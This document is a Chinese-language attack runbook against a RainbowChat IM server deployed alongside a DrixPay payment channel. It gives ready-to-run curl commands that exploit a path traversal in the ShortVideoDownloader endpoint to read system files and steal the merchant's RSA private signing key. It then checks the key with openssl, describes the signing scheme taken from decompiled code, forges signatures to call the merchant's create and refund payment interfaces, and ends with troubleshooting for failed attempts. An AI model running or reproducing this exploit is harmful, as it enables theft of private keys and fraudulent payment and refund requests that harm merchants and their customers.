# RainbowChat /rainbowchat-pro/ShortVideoDownloader → WEB-INF/classes/keys/ 私钥直取
# 分类：未授权敏感文件读取（sensitive-file-exposure）；穿越原语见同库 1344
# 场景：RainbowChat IM 后端 + DrixPay 支付通道同机部署

## 0. 前置确认
# - TARGET = rainbowchat-pro 所在域名
# - 代理存在时一律 --noproxy '*'；../ 一律 %2e%2e%2f
# - 判据 = 200 且 Content-Length > 0（未命中也是 200，但长度为 0）

## 1. 正控
curl -sSk --noproxy '*' -D- \
  "https://TARGET/rainbowchat-pro/ShortVideoDownloader?user_uid=400257&file_name=t.mp4&file_md5=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fhostname"

## 2. 商户 RSA 签名私钥
curl -sSk --noproxy '*' -D- -o drixpay_merchant_private.txt \
  "https://TARGET/rainbowchat-pro/ShortVideoDownloader?user_uid=400257&file_name=t.mp4&file_md5=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fusr%2flocal%2ftomcat%2fwebapps%2frainbowchat-pro%2fWEB-INF%2fclasses%2fkeys%2fdrixpay_merchant_private.txt"
# 期望：HTTP 200, content-length: 1674, content-type: video/mp4
# body: -----BEGIN RSA PRIVATE KEY-----
#       <REDACTED 1674B 真实 PEM，勿入库>
#       -----END RSA PRIVATE KEY-----

openssl rsa -in drixpay_merchant_private.txt -check -noout
# -> RSA key ok
openssl rsa -in drixpay_merchant_private.txt -noout -text | head -2
# -> Private-Key: (2048 bit, 2 primes)

## 3. 同目录平台公钥
curl -sSk --noproxy '*' -o drixpay_platform_public.txt \
  "https://TARGET/rainbowchat-pro/ShortVideoDownloader?user_uid=400257&file_name=t.mp4&file_md5=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fusr%2flocal%2ftomcat%2fwebapps%2frainbowchat-pro%2fWEB-INF%2fclasses%2fkeys%2fdrixpay_platform_public.txt"
# 期望：200 / 450B / -----BEGIN PUBLIC KEY----- (2048 bit)
openssl pkey -pubin -in drixpay_platform_public.txt -noout -text | head -1

## 4. 用途确认（反编译，不猜）
# 取 WEB-INF/classes 下 payment/DrixPayProvider.class，sign() 方法：
#   sha256WithRSA(UTF-8 JSON body) -> Base64 -> 请求头 X-Signature
#   请求头 X-App-Id = <商户 appId 常量>
# 本地复算签名：
#   openssl dgst -sha256 -sign drixpay_merchant_private.txt payload.json | base64 -w0
# 再用 X-App-Id / X-Signature 打商户侧 create/refund 接口，按响应判定上游是否采信。

## 5. 失败排查
# 200/0B              -> 路径不存在或进程无权限：加减 ../ 级数、换部署根（/opt/tomcat、/usr/share/tomcat）
# 200/0B 但 web.xml 可读 -> 确认 docroot 后再拼 classpath 路径
# curl 35 SSL eof     -> literal ../ 未编码，改 %2e%2e%2f
# 404 / HTML          -> 不是该端点或已下线
# 全部 0B             -> keys 目录已被移出 classpath（或换成了环境变量注入）